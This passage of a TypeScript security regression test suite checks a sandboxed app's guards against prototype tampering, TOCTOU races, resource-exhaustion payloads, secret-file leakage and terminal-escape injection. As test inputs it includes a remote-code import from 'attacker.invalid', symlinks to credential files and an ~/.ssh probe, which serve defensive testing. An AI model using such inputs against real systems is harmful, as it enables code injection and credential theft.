        const protoWin = new FakeWinWithProtoName();
        protoWin.Window = FakeWinWithProtoName;
        const protoScoped = installScopedEventListeners({ target: protoWin, label: "Pass60ProtoName" });
        Object.defineProperty(protoWin, "name", { value: "shadowed-secret", writable: true, configurable: true, enumerable: true });
        protoScoped.resetEpoch();
        assert.equal(protoWin.name, "", "resetEpoch must clear shadowed own window.name");
        assert.equal(nativeBackingName, "", "resetEpoch must also invoke native window.name setter");

        lockSandboxBuiltins({ target: fakeWin, includeIterators: false });
        for (const [label, obj] of [
          ["document", fakeDoc],
          ["documentElement", fakeDoc.documentElement],
          ["head", fakeDoc.head],
          ["body", fakeDoc.body],
          ["navigator", fakeNav],
          ["navigator.connection", fakeNav.connection],
          ["screen", fakeScreen],
          ["screen.orientation", fakeScreen.orientation],
          ["history", fakeHistory],
          ["visualViewport", fakeVV],
          ["CSS", fakeCSS],
        ]) {
          assert.equal(Object.isExtensible(obj), false, label + " must be non-extensible after lockSandboxBuiltins");
        }
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Frame sandbox / host singleton seal test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 7. bevy-slice/scripts/notices.py safe_notice_file must reject excluded ancestor segments (.git/config, .env/secret.txt).
  {
    const noticesScript = join(process.cwd(), "bevy-slice", "scripts", "notices.py");
    const tmpDir = mkdtempSync(join(tmpdir(), "omnisynth-notices-p60-"));
    try {
      const crateDir = join(tmpDir, "crate");
      mkdirSync(join(crateDir, ".git"), { recursive: true });
      mkdirSync(join(crateDir, ".env"), { recursive: true });
      mkdirSync(join(crateDir, ".tmp"), { recursive: true });
      writeFileSync(join(crateDir, "LICENSE"), "MIT OK");
      writeFileSync(join(crateDir, ".git", "config"), "[remote]\nurl=https://user:pass@example.com");
      writeFileSync(join(crateDir, ".env", "secret.txt"), "TOKEN=1");
      writeFileSync(join(crateDir, ".tmp", "leak.txt"), "TMP=1");
      symlinkSync(join(crateDir, ".git", "config"), join(crateDir, "NOTICE_GIT"));
      symlinkSync(join(crateDir, ".env", "secret.txt"), join(crateDir, "LICENSE_ENV"));
      const pyCheck = spawnSync(
        "python3",
        [
          "-c",
          `
import ast, pathlib
src = pathlib.Path(${JSON.stringify(noticesScript)}).read_text()
tree = ast.parse(src)
ns = {"Path": pathlib.Path}
for node in tree.body:
    if isinstance(node, (ast.Assign, ast.FunctionDef)):
        if isinstance(node, ast.Assign) and any(isinstance(t, ast.Name) and t.id in ("SENSITIVE_EXTS", "SENSITIVE_NAMES") for t in node.targets):
            exec(compile(ast.Module(body=[node], type_ignores=[]), "<notices>", "exec"), ns)
        elif isinstance(node, ast.FunctionDef) and node.name == "safe_notice_file":
            exec(compile(ast.Module(body=[node], type_ignores=[]), "<notices>", "exec"), ns)
fn = ns["safe_notice_file"]
root = pathlib.Path(${JSON.stringify(crateDir)}).resolve(strict=True)
assert fn(root / "LICENSE", root) == (root / "LICENSE")
assert fn(root / ".git" / "config", root) is None
assert fn(root / ".env" / "secret.txt", root) is None
assert fn(root / ".tmp" / "leak.txt", root) is None
assert fn(root / "NOTICE_GIT", root) is None
assert fn(root / "LICENSE_ENV", root) is None
print("OK")
`,
        ],
        { encoding: "utf8", timeout: 5000 },
      );
      assert.equal(pyCheck.status, 0, `notices.py ancestor-segment check failed: ${pyCheck.stderr}`);
      assert.equal(pyCheck.stdout.trim(), "OK");
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  }
});

test("Pass 61: Array.prototype/iterator bypasses, WebGL1 bufferData, Canvas2D drop-shadow math fns, AVIF irot & duplicate EXIF 0x0112, SVG offset-path/baseline-shift, FontFace resurrection, PannerNode invalid-enum, singleton seals, Blob URL bounds, bridge TOCTOU/oracle, and --json C1 escaping", async () => {
  // 1. Array.prototype numeric index accessors & Symbol.iterator tampering must NOT bypass worklet, CSS, SVG, or AVIF guards.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { createWorkletModuleAnalyzer } from "./shared/worklet-guard.ts";
        import { extractCssDataUrls, inspectSvgPayload } from "./shared/graphics-budget.ts";

        const analyze = createWorkletModuleAnalyzer();
        for (let i = 0; i < 8; i++) {
          Object.defineProperty(Array.prototype, i, {
            configurable: true,
            set() {},
            get() { return { kind: "other", value: "0", depth: 0, start: 0, end: 1 }; },
          });
        }
        Array.prototype[Symbol.iterator] = function* () {};

        const staticRes = analyze('import "https://attacker.invalid/evil.js";');
        assert.equal(staticRes.specifiers.length, 1);
        assert.equal(staticRes.specifiers[0].value, "https://attacker.invalid/evil.js");
        assert.throws(() => analyze('import("https://attacker.invalid/evil.js");'), /dynamic import/i);

        const cssUrls = extractCssDataUrls('background: url("data:image/svg+xml,<svg width=99999 height=99999/>")');
        assert.equal(cssUrls.length, 1);

        const enc = (s) => new TextEncoder().encode(s);
        const svgBadFilter = inspectSvgPayload(enc('<svg width="99999" height="99999"><filter id="f"><feGaussianBlur stdDeviation="9999"/></filter></svg>'));
        assert.equal(svgBadFilter.ok, false);
        const svgBadScale = inspectSvgPayload(enc('<svg width="100" height="100"><g transform="scale(9999)"><filter id="f" width="99999"><feGaussianBlur stdDeviation="10"/></filter></g></svg>'));
        assert.equal(svgBadScale.ok, false);
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Array.prototype/iterator guard test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 2. WebGL %MapIteratorPrototype%/%SetIteratorPrototype% tampering, WebGL 1.0 & WebGL2 ArrayBuffer 5-arg bufferData bypass, and Canvas2D drop-shadow math functions.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { installGraphicsAllocationGuards, MAX_WEBGL_BUFFER_BYTES } from "./shared/graphics-budget.ts";

        const origMapIter = Object.getPrototypeOf(new Map().values());
        const origSetIter = Object.getPrototypeOf(new Set().values());
        let lastGl1BufArgs = null;
        let lastGl2BufArgs = null;
        class FakeWebGL {
          constructor() { this.tex = null; this.buf = null; this.fbo = null; this.fboAtt = new Map(); }
          createTexture() { return { kind: "tex" }; }
          createBuffer() { return { kind: "buf" }; }
          createFramebuffer() { return { kind: "fbo" }; }
          bindTexture(_t, tex) { this.tex = tex; }
          bindBuffer(_t, buf) { this.buf = buf; }
          bindFramebuffer(_t, fbo) { this.fbo = fbo; }
          getParameter(p) {
            if (p === 0x8069) return this.tex;
            if (p === 0x8894) return this.buf;
            if (p === 0x8ca6) return this.fbo;
            return null;
          }
          getBufferParameter() { return 0; }
          texImage2D() {}
          framebufferTexture2D(_t, att, _tt, tex) {
            if (this.fbo) this.fboAtt.set(att, tex);
          }
          getFramebufferAttachmentParameter(_t, att, pname) {
            const obj = this.fbo ? this.fboAtt.get(att) ?? null : null;
            if (pname === 0x8cd0) return obj ? 0x1702 : 0; // OBJECT_TYPE -> TEXTURE / NONE
            if (pname === 0x8cd1) return obj; // OBJECT_NAME
            return null;
          }
          deleteTexture() {}
          deleteFramebuffer() {}
          bufferData(...args) { lastGl1BufArgs = args; }
        }
        class FakeWebGL2 extends FakeWebGL {
          getParameter(p) { return super.getParameter(p); }
          bufferData(...args) { lastGl2BufArgs = args; }
        }
        class FakeCtx2D {
          constructor() { this._f = "none"; }
          get filter() { return this._f; }
          set filter(v) { this._f = v; }
        }
        globalThis.WebGLRenderingContext = FakeWebGL;
        globalThis.WebGL2RenderingContext = FakeWebGL2;
        globalThis.CanvasRenderingContext2D = FakeCtx2D;

        const { webgl } = installGraphicsAllocationGuards({ maxDim: 4096, maxLiveWebglBytes: 256 * 1024 * 1024 });

        // Tamper Map/Set iterator prototypes AFTER guard install.
        origMapIter[Symbol.iterator] = function* () {};
        origSetIter[Symbol.iterator] = function* () {};

        const gl1 = new FakeWebGL();
        const tex = gl1.createTexture();
        gl1.bindTexture(0x0de1, tex);
        gl1.texImage2D(0x0de1, 0, 0x1908, 4096, 4096, 0, 0x1908, 0x1401, null);
        const beforeMip = webgl.liveBytes();
        assert.ok(beforeMip >= 64 * 1024 * 1024);
        // Uploading a 1x1 level-1 mip must NOT shrink level-0 VRAM to 4 bytes.
        gl1.texImage2D(0x0de1, 1, 0x1908, 1, 1, 0, 0x1908, 0x1401, null);
        assert.ok(webgl.liveBytes() >= 64 * 1024 * 1024, "level-1 mip must not zero level-0 VRAM");

        // Attaching texture to FBO and deleting texture must retain VRAM despite SetIterator tampering.
        const fbo = gl1.createFramebuffer();
        gl1.bindFramebuffer(0x8d40, fbo);
        gl1.framebufferTexture2D(0x8d40, 0x8ce0, 0x0de1, tex, 0);
        gl1.bindFramebuffer(0x8d40, null);
        gl1.deleteTexture(tex);
        assert.ok(webgl.liveBytes() >= 64 * 1024 * 1024, "FBO-retained texture VRAM must stay billed");
        gl1.deleteFramebuffer(fbo);
        assert.equal(webgl.liveBytes(), 0, "deleting FBO releases retained texture VRAM");

        // WebGL 1.0 bufferData must ignore 5-arg length and enforce full view byteLength.
        const b1 = gl1.createBuffer();
        gl1.bindBuffer(0x8892, b1);
        const oversizedView = new Uint8Array(MAX_WEBGL_BUFFER_BYTES + 1024);
        assert.throws(() => gl1.bufferData(0x8892, oversizedView, 0x88e4, 0, 1), /exceeds maximum/i);
        const smallView = new Uint8Array(4096);
        gl1.bufferData(0x8892, smallView, 0x88e4, 0, 1);
        assert.equal(lastGl1BufArgs.length, 3, "WebGL 1.0 must forward only 3 args");
        assert.equal(webgl.liveBytes(), 4096, "WebGL 1.0 must bill full view byteLength");

        // WebGL 2.0 bufferData with raw ArrayBuffer must NOT honor 5-arg length (WebGL2 §3.7.4).
        const gl2 = new FakeWebGL2();
        const b2 = gl2.createBuffer();
        gl2.bindBuffer(0x8892, b2);
        const oversizedAb = new ArrayBuffer(MAX_WEBGL_BUFFER_BYTES + 1024);
        assert.throws(() => gl2.bufferData(0x8892, oversizedAb, 0x88e4, 0, 1), /exceeds maximum/i);
        // WebGL 2.0 with TypedArray view still supports bounded slice.
        gl2.bufferData(0x8892, oversizedView, 0x88e4, 0, 1024);
        assert.equal(lastGl2BufArgs.length, 5);
        assert.equal(webgl.liveBytes(), 4096 + 1024);

        // Canvas2D drop-shadow rejects CSS Values 4 math functions and arbitrary non-color nested functions.
        const ctx = new FakeCtx2D();
        ctx.filter = "drop-shadow(2px 4px 8px rgba(0, 0, 0, 0.5))";
        assert.throws(() => { ctx.filter = "drop-shadow(0px 0px abs(50000px))"; }, /dynamic CSS functions|not allowed/i);
        assert.throws(() => { ctx.filter = "drop-shadow(0px 0px hypot(50000px, 50000px))"; }, /dynamic CSS functions|not allowed/i);
        assert.throws(() => { ctx.filter = "drop-shadow(0px 0px customfn(50000px))"; }, /not allowed/i);
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `WebGL/Canvas2D Pass 61 test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 3. AVIF unassociated irot, duplicate EXIF 0x0112 / count>1, and SVG offset-path/baseline-shift.
  {
    const { inspectEncodedImageDimensions, inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
    const box = (type: string, body: Uint8Array): Uint8Array => {
      const out = new Uint8Array(8 + body.length);
      const dv = new DataView(out.buffer);
      dv.setUint32(0, out.length, false);
      for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
      out.set(body, 8);
      return out;
    };
    const concat = (...parts: Uint8Array[]): Uint8Array => {
      const total = parts.reduce((n, p) => n + p.length, 0);
      const out = new Uint8Array(total);
      let off = 0;
      for (const p of parts) {
        out.set(p, off);
        off += p.length;
      }
      return out;
    };
    // 1x4096 AVIF with irot=1: must set BOTH swappedOrientation and maybeRotated so 1D resize bounds both orientations.
    const ftyp = box("ftyp", new Uint8Array([0x61, 0x76, 0x69, 0x66, 0, 0, 0, 0, 0x6d, 0x69, 0x66, 0x31]));
    const ispeBody = new Uint8Array(12);
    new DataView(ispeBody.buffer).setUint32(4, 1, false);
    new DataView(ispeBody.buffer).setUint32(8, 4096, false);
    const ipco = box("ipco", concat(box("ispe", ispeBody), box("irot", new Uint8Array([1]))));
    const meta = box("meta", concat(new Uint8Array(4), box("iprp", ipco)));
    const avif = concat(ftyp, meta);
    const avifRes = inspectEncodedImageDimensions(avif);
    assert.equal(avifRes.ok, true);
    if (avifRes.ok) {
      assert.equal(avifRes.swappedOrientation, true);
      assert.equal(avifRes.maybeRotated, true, "AVIF irot must set maybeRotated=true to bound unassociated/multi-irot orientation");
    }

    // 4096x1 JPEG with duplicate EXIF 0x0112 (first=1 normal, second=6 swapped) -> must set maybeRotated=true.
    const makeExifJpeg = (entries: Array<{ tag: number; type: number; count: number; val: number }>): Uint8Array => {
      const tiff = new Uint8Array(8 + 2 + entries.length * 12 + 4);
      const tdv = new DataView(tiff.buffer);
      tiff[0] = 0x49; tiff[1] = 0x49; // II little-endian
      tdv.setUint16(2, 42, true);
      tdv.setUint32(4, 8, true);
      tdv.setUint16(8, entries.length, true);
      for (let i = 0; i < entries.length; i++) {
        const off = 10 + i * 12;
        tdv.setUint16(off, entries[i].tag, true);
        tdv.setUint16(off + 2, entries[i].type, true);
        tdv.setUint32(off + 4, entries[i].count, true);
        tdv.setUint16(off + 8, entries[i].val, true);
      }
      const exifPayload = concat(new Uint8Array([0x45, 0x78, 0x69, 0x66, 0, 0]), tiff);
      const app1 = new Uint8Array(4 + exifPayload.length);
      app1[0] = 0xff; app1[1] = 0xe1;
      new DataView(app1.buffer).setUint16(2, 2 + exifPayload.length, false);
      app1.set(exifPayload, 4);
      const sof0 = new Uint8Array([0xff, 0xc0, 0x00, 0x0b, 8, 0x00, 0x01, 0x10, 0x00, 1, 1, 0x11, 0]);
      return concat(new Uint8Array([0xff, 0xd8]), app1, sof0, new Uint8Array([0xff, 0xd9]));
    };
    const dupExif = inspectEncodedImageDimensions(
      makeExifJpeg([
        { tag: 0x0112, type: 3, count: 1, val: 1 },
        { tag: 0x0112, type: 3, count: 1, val: 6 },
      ]),
    );
    assert.equal(dupExif.ok, true);
    if (dupExif.ok) {
      assert.equal(dupExif.maybeRotated, true, "duplicate EXIF 0x0112 must set maybeRotated=true");
    }
    const countGt1Exif = inspectEncodedImageDimensions(
      makeExifJpeg([{ tag: 0x0112, type: 3, count: 2, val: 1 }]),
    );
    assert.equal(countGt1Exif.ok, true);
    if (countGt1Exif.ok) {
      assert.equal(countGt1Exif.maybeRotated, true, "EXIF 0x0112 with count !== 1 must set maybeRotated=true");
    }

    // SVG offset-path, offset, and baseline-shift blocked on filtered SVGs.
    const encSvg = (s: string) => new TextEncoder().encode(s);
    assert.equal(
      inspectSvgPayload(encSvg(`<svg width="100" height="100"><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><g filter="url(#f)"><rect style="offset-path: path('M 100000 100000')"/></g></svg>`)).ok,
      false,
    );
    assert.equal(
      inspectSvgPayload(encSvg(`<svg width="100" height="100"><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><g filter="url(#f)"><text><tspan baseline-shift="100000px">X</tspan></text></g></svg>`)).ok,
      false,
    );
    assert.equal(
      inspectSvgPayload(encSvg(`<svg width="100" height="100"><filter id="f"><feGaussianBlur stdDeviation="4"/></filter><g filter="url(#f)"><text><tspan style="baseline-shift: 100000px">X</tspan></text></g></svg>`)).ok,
      false,
    );
  }

  // 4. FontFace prototype lockdown before global delete, DocumentTimeline seal, PannerNode invalid-enum, singleton seals, and URL.createObjectURL bounds/revocation.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        import { installUntrustedFrameSandbox, installReusedFrameAsyncGuards } from "./shared/frame-sandbox.ts";
        import { installAudioAllocationGuards, HRTF_DATABASE_SAMPLES, HRTF_PANNER_NODE_SAMPLES } from "./shared/audio-budget.ts";
        import { installGraphicsAllocationGuards, MAX_LIVE_BLOB_URL_BYTES } from "./shared/graphics-budget.ts";
        import { lockSandboxBuiltins } from "./shared/strudel-sandbox.ts";

        // Let Node 22's lazy undici llhttp WebAssembly initialization settle before
        // installUntrustedFrameSandbox() deletes globalThis.WebAssembly.
        if (typeof fetch === "function") {
          try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
        }
        await new Promise((r) => setTimeout(r, 50));

        class FakeFontFace {
          load() { return Promise.resolve(this); }
          get loaded() { return Promise.resolve(this); }
        }
        class FakeFontFaceSet {
          add() {}
          load() { return Promise.resolve([]); }
          get ready() { return Promise.resolve(this); }
        }
        class FakeAnimationTimeline {}
        class FakeDocumentTimeline extends FakeAnimationTimeline {}
        class FakeCrypto {
          getRandomValues(a) { return a; }
          randomUUID() { return "00000000-0000-4000-8000-000000000000"; }
        }
        class FakePannerNode {
          constructor(ctx, opts) {
            this.context = ctx;
            this._pm = opts?.panningModel === "HRTF" ? "HRTF" : "equalpower";
          }
          get panningModel() { return this._pm; }
          set panningModel(v) {
            // Blink WebIDL enum silently ignores invalid enum values.
            if (v === "equalpower" || v === "HRTF") this._pm = v;
          }
        }
        class FakeAudioContext {
          constructor() { this.sampleRate = 48000; }
          createPanner() { return new FakePannerNode(this); }
        }

        const fontFaceProto = FakeFontFace.prototype;
        const docTimelineProto = FakeDocumentTimeline.prototype;
        const fakeFonts = new FakeFontFaceSet();
        const fakeTimeline = new FakeDocumentTimeline();
        const fakeBodyStyle = {};
        const fakeImpl = {};
        const fakeStyleSheets = {};
        const fakeCrypto = new FakeCrypto();
        const revokedUrls = [];
        let urlSeq = 0;

        globalThis.FontFace = FakeFontFace;
        globalThis.FontFaceSet = FakeFontFaceSet;
        globalThis.AnimationTimeline = FakeAnimationTimeline;
        globalThis.DocumentTimeline = FakeDocumentTimeline;
        globalThis.Crypto = FakeCrypto;
        Object.defineProperty(globalThis, "crypto", { value: fakeCrypto, configurable: true, writable: true });
        globalThis.document = {
          fonts: fakeFonts,
          timeline: fakeTimeline,
          implementation: fakeImpl,
          styleSheets: fakeStyleSheets,
          body: { style: fakeBodyStyle, classList: {}, dataset: {}, attributes: {} },
          head: { style: {}, classList: {}, dataset: {}, attributes: {} },
          documentElement: { style: {}, classList: {}, dataset: {}, attributes: {} },
        };
        globalThis.PannerNode = FakePannerNode;
        globalThis.BaseAudioContext = FakeAudioContext;
        globalThis.AudioContext = FakeAudioContext;
        globalThis.URL = {
          createObjectURL() { return "blob:null/" + (++urlSeq); },
          revokeObjectURL(u) { revokedUrls.push(u); },
        };

        installUntrustedFrameSandbox({ label: "test-frame" });
        // FontFace.prototype must be locked even though globalThis.FontFace was deleted.
        assert.equal(globalThis.FontFace, undefined);
        assert.equal(fontFaceProto.constructor, undefined, "FontFace.prototype.constructor must be scrubbed");
        assert.equal(Object.isExtensible(fontFaceProto), false, "FontFace.prototype must be non-extensible");
        assert.throws(() => fontFaceProto.load(), /disabled/i);
        assert.throws(() => fontFaceProto.loaded, /disabled/i);
        assert.equal(docTimelineProto.constructor, undefined, "DocumentTimeline.prototype.constructor must be scrubbed");
        assert.equal(Object.isExtensible(docTimelineProto), false, "DocumentTimeline.prototype must be non-extensible");

        installReusedFrameAsyncGuards({ label: "test-frame", getEpoch: () => 1 });
        assert.equal(Object.getOwnPropertyDescriptor(fakeFonts, "then")?.value, undefined);
        assert.equal(Object.getOwnPropertyDescriptor(fakeFonts, "then")?.configurable, false);
        assert.equal(Object.isExtensible(fakeFonts), false);

        const audioBudget = installAudioAllocationGuards({
          maxLiveSamples: HRTF_DATABASE_SAMPLES + HRTF_PANNER_NODE_SAMPLES * 2,
        });
        const ctx = new globalThis.AudioContext();
        const p1 = new globalThis.PannerNode(ctx, { panningModel: "HRTF" });
        const afterHrtf = audioBudget.liveSamples();
        assert.equal(afterHrtf, HRTF_DATABASE_SAMPLES + HRTF_PANNER_NODE_SAMPLES);
        // Assigning an invalid enum value must NOT release tracked HRTF samples!
        p1.panningModel = "bogus-invalid-enum";
        assert.equal(p1.panningModel, "HRTF");
        assert.equal(audioBudget.liveSamples(), afterHrtf, "invalid enum must not release HRTF budget");
        // Valid transition to equalpower DOES release the node samples.
        p1.panningModel = "equalpower";
        assert.equal(audioBudget.liveSamples(), HRTF_DATABASE_SAMPLES);

        // Graphics Blob URL byte cap and epoch revocation.
        const gfxGuards = installGraphicsAllocationGuards();
        const bigBlob = new Blob([new Uint8Array(32 * 1024 * 1024)]);
        const urls = [];
        for (let i = 0; i < Math.floor(MAX_LIVE_BLOB_URL_BYTES / (32 * 1024 * 1024)); i++) {
          urls.push(globalThis.URL.createObjectURL(bigBlob));
        }
        assert.throws(() => globalThis.URL.createObjectURL(bigBlob), /cumulative live Blob URL bytes/i);
        gfxGuards.revokeTrackedBlobUrls();
        assert.equal(revokedUrls.length, urls.length, "revokeTrackedBlobUrls must revoke every tracked Blob URL");
        // After epoch revocation, budget is restored.
        const afterResetUrl = globalThis.URL.createObjectURL(bigBlob);
        assert.ok(afterResetUrl.startsWith("blob:"));
        // Creating > MAX_TRACKED_BLOB_URLS (4096) tiny URLs must fail closed instead of evicting bigBlob's size accounting.
        const tinyBlob = new Blob(["a"]);
        for (let i = 1; i < 4096; i++) {
          globalThis.URL.createObjectURL(tinyBlob);
        }
        assert.throws(() => globalThis.URL.createObjectURL(tinyBlob), /active Blob URL count exceeds maximum/i);
        gfxGuards.revokeTrackedBlobUrls();

        // lockSandboxBuiltins seals Crypto, crypto, Intl, Intl.NumberFormat.prototype, document.timeline, implementation, styleSheets, body.style.
        lockSandboxBuiltins();
        assert.equal(Object.isExtensible(FakeCrypto.prototype), false);
        assert.equal(Object.isExtensible(fakeCrypto), false);
        assert.equal(Object.isExtensible(Intl), false);
        assert.equal(Object.isExtensible(Intl.NumberFormat.prototype), false);
        assert.equal(Object.isExtensible(fakeTimeline), false);
        assert.equal(Object.isExtensible(fakeImpl), false);
        assert.equal(Object.isExtensible(fakeStyleSheets), false);
        assert.equal(Object.isExtensible(fakeBodyStyle), false);
        console.log("OK");
        `,
      ],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.equal(res.status, 0, `Frame/Audio/Singleton/Blob Pass 61 test failed: ${res.stderr}`);
    assert.equal(res.stdout.trim(), "OK");
  }

  // 5. Bridge attachment pinned (dev, ino), lexical pre-realpath sensitive blocking (oracle fix), and uniform bridge error.
  {
    const { statSync } = await import("node:fs");
    const tmpDir = mkdtempSync(join(tmpdir(), "omnisynth-pass61-bridge-"));
    try {
      const home = join(tmpDir, "home");
      const safeDir = join(home, "Music");
      mkdirSync(safeDir, { recursive: true });
      const safeFile = join(safeDir, "chord.txt");
      writeFileSync(safeFile, "Cmaj7");

      // Real filesystem check returns pinned (dev, ino) matching statSync.
      const allowed = resolveAllowedBridgeAttachmentPath(safeFile, { home });
      assert.equal(allowed.ok, true);
      if (allowed.ok) {
        const st = statSync(allowed.realPath);
        assert.equal(allowed.dev, st.dev);
        assert.equal(allowed.ino, st.ino);
      }

      // Lexical policy check blocks ~/.ssh/* BEFORE resolveReal is ever called on the target path (eliminates existence oracle).
      let probeResolved = false;
      const probeRes = resolveAllowedBridgeAttachmentPath(join(home, ".ssh", "nonexistent_key_probe"), {
        home,
        resolveReal: (p) => {
          if (p.includes("nonexistent_key_probe")) probeResolved = true;
          return p;
        },
      });
      assert.equal(probeRes.ok, false);
      assert.equal(probeResolved, false, "sensitive directory probe must fail lexically before realpathSync");

      // Bridge prepareAttachments emits uniform error and reverifyEntry verifies (dev, ino).
      const bridgeSrc = readFileSync(resolve(process.cwd(), "electron/bridge.ts"), "utf8");
      assert.match(bridgeSrc, /throw new BridgeAttachmentBlockedError\("attachment path is blocked or unavailable"\)/);
      assert.match(bridgeSrc, /check\.dev !== entry\.dev \|\|\s*check\.ino !== entry\.ino/);
      assert.doesNotMatch(bridgeSrc, /statSync\(check\.realPath\)/);
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  }

  // 6. CLI --json output escapes DEL and C1 controls (U+007F-U+009F) to prevent 8-bit CSI/OSC injection.
  {
    const cliMainSrc = readFileSync(resolve(process.cwd(), "cli/main.ts"), "utf8");
    assert.match(cliMainSrc, /function safeJsonStringify\(/);
    assert.match(cliMainSrc, /\[\\u007f-\\u009f\]/);
    const cliRes = spawnSync(
      process.execPath,
      ["cli/omnisynth.mjs", "analyze", "nonexistent-\u009b31mINJECT.wav", "--json"],
      { encoding: "utf8", timeout: 10000 },
    );
    assert.notEqual(cliRes.status, 0);
    assert.equal(cliRes.stdout.includes("\u009b"), false, "--json stdout must not emit raw C1 CSI U+009B");
    assert.equal(cliRes.stdout.includes("\\u009b"), true, "--json stdout must escape C1 CSI as \\u009b");
    const parsed = JSON.parse(cliRes.stdout);
    assert.equal(parsed.ok, false);
  }
});

test("Pass 62: createImageBitmap/createPattern TOCTOU, multi-frame aspectUncertain/AVIF clap+tkhd, SVG miterlimit/font-size-adjust/shadow, audio length-TOCTOU/HRTF float32/primordials, frame DataTransfer/TrustedTypes/ReadableStream.from/resets, Electron switches & QA symlink/chmod", async () => {
  const graphicsModUrl = pathToFileURL(resolve(process.cwd(), "shared/graphics-budget.ts")).href;
  const audioModUrl = pathToFileURL(resolve(process.cwd(), "shared/audio-budget.ts")).href;
  const frameModUrl = pathToFileURL(resolve(process.cwd(), "shared/frame-sandbox.ts")).href;

  // 1. Graphics: createImageBitmap option-getter & uncoerced-enum TOCTOU, createPattern repetition TOCTOU,
  //    multi-frame/crop aspectUncertain (GIF, ICO, WebP, AVIF clap/tkhd/multi-ispe), SVG miterlimit/font-size-adjust/text-shadow,
  //    and isXmlMimeType parameter stripping.
  {
    const res = spawnSync(
      process.execPath,
      [
        "--input-type=module",
        "-e",
        `
        import assert from "node:assert/strict";
        const {
          installGraphicsAllocationGuards,
          inspectEncodedImageDimensions,
          inspectSvgPayload,
        } = await import(${JSON.stringify(graphicsModUrl)});

        // Mock OffscreenCanvas, CanvasRenderingContext2D, ImageBitmap, createImageBitmap, Blob.
        class FakeOffscreenCanvas {
          constructor(w, h) { this._w = w; this._h = h; }
          get width() { return this._w; }
          set width(v) { this._w = v; }
          get height() { return this._h; }
          set height(v) { this._h = v; }
          getContext() { return null; }
        }
        class FakeImageBitmap {
          constructor(w, h) { this._w = w; this._h = h; this.closed = false; }
          get width() { return this._w; }
          get height() { return this._h; }
          close() { this.closed = true; }
        }
        let lastPatternSrcDims = null;
        class FakeCtx2D {
          createPattern(src, rep) {
            const repStr = rep === null ? "" : String(rep);
            lastPatternSrcDims = [src.width, src.height, repStr];
            return { kind: "pattern" };
          }
          drawImage(src, ...nums) { return [src.width, src.height, nums.map(Number)]; }
        }
        let lastBitmapCall = null;
        globalThis.OffscreenCanvas = FakeOffscreenCanvas;
        globalThis.ImageBitmap = FakeImageBitmap;
        globalThis.CanvasRenderingContext2D = FakeCtx2D;
        globalThis.createImageBitmap = async (src, opts) => {
          // Simulate native WebIDL enum coercion occurring inside Chromium after JS wrapper returns.
          if (opts && opts.resizeQuality !== undefined) String(opts.resizeQuality);
          lastBitmapCall = { w: src.width, h: src.height, opts };
          const rw = opts?.resizeWidth;
          const rh = opts?.resizeHeight;
          const outW = rw ?? src.width;
          const outH = rh ?? (rw ? Math.round((rw * src.height) / src.width) : src.height);
          return new FakeImageBitmap(outW, outH);
        };

        const guards = installGraphicsAllocationGuards({ maxDim: 4096, maxLiveGraphicsBytes: 128 * 1024 * 1024 });

        // 1a. createImageBitmap option-getter TOCTOU: shrinking canvas inside resizeWidth getter must be
        //     observed BEFORE readBitmapSourceDims(), preventing an unbounded 4096x1048576 resize.
        const c1 = new FakeOffscreenCanvas(4096, 4096);
        const bm1 = await globalThis.createImageBitmap(c1, {
          get resizeWidth() { c1.width = 16; return 4096; },
        });
        assert.ok(bm1.width <= 4096 && bm1.height <= 4096, "getter-shrunk canvas must stay <= 4096 on both axes");
        assert.equal(lastBitmapCall.opts.resizeHeight, 4096, "single-axis resize must clamp derived height to maxDim");
        bm1.close();
        c1.width = 1; c1.height = 1;

        // 1b. createImageBitmap uncoerced enum TOCTOU: resizeQuality.toString() must run BEFORE srcDims capture.
        const c2 = new FakeOffscreenCanvas(4096, 4096);
        const bm2 = await globalThis.createImageBitmap(c2, {
          resizeWidth: 4096,
          resizeQuality: { toString() { c2.width = 16; return "low"; } },
        });
        assert.ok(bm2.width <= 4096 && bm2.height <= 4096, "enum toString()-shrunk canvas must stay <= 4096");
        assert.equal(typeof lastBitmapCall.opts.resizeQuality, "string", "enum option must be coerced to primitive string");
        bm2.close();
        c2.width = 1; c2.height = 1;

        // 1c. Canvas2D.createPattern repetition.toString() TOCTOU: must reserve post-coercion 4096x4096 (64 MiB)
        //     bytes so resizing c3 to 64 MiB inside repetition.toString() causes createPattern to exceed 128 MiB
        //     (c1 4B + c2 4B + c3 64 MiB + pattern 64 MiB > 128 MiB) instead of reserving only 4 bytes.
        const c3 = new FakeOffscreenCanvas(1, 1);
        const ctx = new FakeCtx2D();
        assert.throws(() => {
          ctx.createPattern(c3, { toString() { c3.width = 4096; c3.height = 4096; return "repeat"; } });
        }, /createPattern exceeds maximum budget/i, "createPattern must reserve full post-coercion 64 MiB budget");
        c3.width = 1;
        c3.height = 1;

        // 1d. GIF logical screen 16x4096 + sub-frame at left=4000, fw=96 -> aspectUncertain=true.
        const gifBytes = new Uint8Array([
          0x47, 0x49, 0x46, 0x38, 0x39, 0x61, // GIF89a
          0x10, 0x00, 0x00, 0x10, // lsW=16, lsH=4096
          0x00, 0x00, 0x00,       // packed/bg/aspect
          0x2c,                   // image descriptor
          0xa0, 0x0f, 0x00, 0x00, // left=4000, top=0
